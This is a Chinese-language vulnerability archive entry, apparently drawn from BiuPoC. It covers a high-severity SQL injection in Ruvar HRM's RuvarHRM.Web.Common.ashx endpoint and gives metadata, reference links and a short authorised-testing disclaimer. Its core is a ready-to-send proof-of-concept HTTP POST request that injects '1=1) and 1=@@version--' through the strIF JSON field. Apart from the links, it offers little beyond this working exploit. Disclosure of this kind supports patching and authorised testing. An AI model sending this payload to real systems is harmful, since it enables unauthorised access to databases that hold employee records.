---
title: Ruvar HRM RuvarHRM.Web.Common.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: ruvar_hrm
published: '2025-10-29'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1983362357128204288
biupoc_url: https://poc.biu.life/ti/73Ax5RiPFKI6_guZcAUCJMKoBWBzBEK-xTm22DZP1Ey5iLXykCIBj5TEwErRcZ00uu7fKBGOAWMO5W0r3QUF3hIAWWdzQzg
references:
- https://cn-sec.com/archives/4643677.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.gm7.org/archives/32778
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0150075
- https://cn-sec.com/archives/4607079.html
---

# Ruvar HRM RuvarHRM.Web.Common.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/73Ax5RiPFKI6_guZcAUCJMKoBWBzBEK-xTm22DZP1Ey5iLXykCIBj5TEwErRcZ00uu7fKBGOAWMO5W0r3QUF3hIAWWdzQzg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：ruvar_hrm
- **收录日期**：2025-10-29
- **PoC 状态**：Public

## 描述

Ruvar HRM RuvarHRM.Web.Common.ashx SQL注入漏洞

## PoC

```http
POST /ajaxpro/RuvarHRM.Web.Common.get_account_by_tree,RuvarHRM.Web.Common.ashx HTTP/1.1
Host: 
Content-Type: application/json
X-Ajaxpro-Method: SearchUsers

{"strIF":"1=1) and 1=@@version--","deptPv":"0","strUserType":"all"}
```

独立文件：[`pocs/2025/2025_ruvar-hrm-ruvarhrm-web-common-ashx-sql注入漏洞.http`](../../pocs/2025/2025_ruvar-hrm-ruvarhrm-web-common-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1983362357128204288
- https://cn-sec.com/archives/4643677.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.gm7.org/archives/32778
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0150075
- https://cn-sec.com/archives/4607079.html
